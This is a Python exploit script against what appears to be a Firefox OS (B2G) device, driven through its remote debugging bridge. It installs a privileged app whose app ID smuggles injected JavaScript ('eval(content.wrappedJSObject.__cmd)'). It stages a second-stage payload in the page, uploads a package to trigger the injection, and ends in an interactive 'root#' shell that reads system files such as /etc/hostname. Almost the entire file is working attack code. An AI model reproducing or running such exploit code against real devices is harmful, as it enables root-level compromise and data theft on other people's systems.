import sys, json, time, io, zipfile
sys.path.insert(0, '/tmp')
from bridge_client import req

STAGE = open('/tmp/stage2_bridge.js').read()
ts = int(time.time()) % 100000
host = "z%d" % (ts % 10000)
P = "eval(content.wrappedJSObject.__cmd);"
AID = "');" + P + ";('@" + host
MU = "app://" + AID + "/manifest.webapp"
print("P", len(P), "AID", len(AID))
assert len(AID) <= 255 and "/" not in P and "[" not in P and "]" not in P

man = {"name": "P", "version": "1.0",
       "launch_path": "/index.html", "type": "privileged",
       "permissions": {"systemXHR": {}}}
meta = {"origin": "app://" + host, "manifestURL": MU,
        "installOrigin": "app://" + host}
r = req({"op": "webapps", "type": "install",
         "params": {"appId": "hw%05d" % ts, "manifest": man, "metadata": meta},
         "want": ["appId", "error"], "timeout": 15})
print("hosted", json.dumps(r.get("packets"))[:80])

def find():
    r = req({"op": "webapps", "type": "getAppActor",
             "params": {"manifestURL": MU},
             "want": ["actor", "error"], "timeout": 10})
    return next((p["actor"] for p in r.get("packets", [])
                  if isinstance(p.get("actor"), dict)), None)

actor = None
for _ in range(4):
    req({"op": "webapps", "type": "launch",
         "params": {"manifestURL": MU},
         "want": ["error"], "timeout": 10})
    for _ in range(5):
        time.sleep(1)
        actor = find()
        if actor: break
    if actor: break
print("frame", (actor or {}).get("actor"), "url", (actor or {}).get("url"))
if not actor:
    sys.exit("no frame")
tab = actor["actor"]; con = actor["consoleActor"]
req({"op": "raw", "to": tab, "type": "attach", "want": ["type"], "timeout": 8})

def ev(e):
    r = req({"op": "raw", "to": con, "type": "evaluateJS",
             "params": {"text": e},
             "want": ["result", "exception", "error"], "timeout": 25})
    for p in r.get("packets", []):
        if "result" in p: return p["result"]
        if p.get("exception"): return "EXC " + str(p["exception"])
        if p.get("error"): return "ERR " + str(p["error"])
    return None

print("set __cmd:", str(ev("window.__cmd = %s; String(window.__cmd.length)" % json.dumps(STAGE)))[:40])

buf = io.BytesIO()
with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("manifest.webapp",
               json.dumps({"name": "X", "version": "1.0",
                           "launch_path": "/index.html", "type": "web"}))
data = buf.getvalue()
def install_aid():
    r = req({"op": "webapps", "type": "uploadPackage",
             "params": {"bulk": False},
             "want": ["actor"], "timeout": 10})
    up = next((p["actor"] for p in r.get("packets", [])
               if isinstance(p.get("actor"), str)), None)
    for off in range(0, len(data), 4096):
        chunk = data[off:off + 4096].decode("latin-1")
        req({"op": "raw", "to": up, "type": "chunk",
             "params": {"chunk": chunk},
             "want": ["written"], "timeout": 10})
    req({"op": "raw", "to": up, "type": "done",
         "params": {}, "want": ["__x__"], "timeout": 2})
    return req({"op": "webapps", "type": "install",
                "params": {"appId": AID, "upload": up},
                "want": ["appId", "error"], "timeout": 20})

print("inject", json.dumps(install_aid().get("packets"))[:80])
time.sleep(2)
try:
    import rr
    d, m = rr.readfile("/tmp/stage2_ok")
    print("stage2_ok:", (d.decode("utf-8", "replace") if d else "MISSING"), "|", m)
except Exception as e:
    print("stage2_ok check:", e)

def sh(e):
    rc = ev("window.__rq=%s;(window.__rc=(window.__rc||0)+1)" % json.dumps(e))
    for _ in range(80):
        time.sleep(0.1)
        if str(ev("String(window.__rr)")) == str(rc):
            return ev("String(window.__rs)")
    return "TIMEOUT"
print("1+1 ->", sh("1+1"))
print("info0 ->", sh("info0()"))
print("hostname ->", sh("rd('/etc/hostname')"))
print("profile ->", str(sh("ls('/apps_nv/b2g/profile')"))[:120])
try:
    while True:
        line = input("root# ")
        if line.strip(): print(sh(line))
except (EOFError, KeyboardInterrupt):
    print()
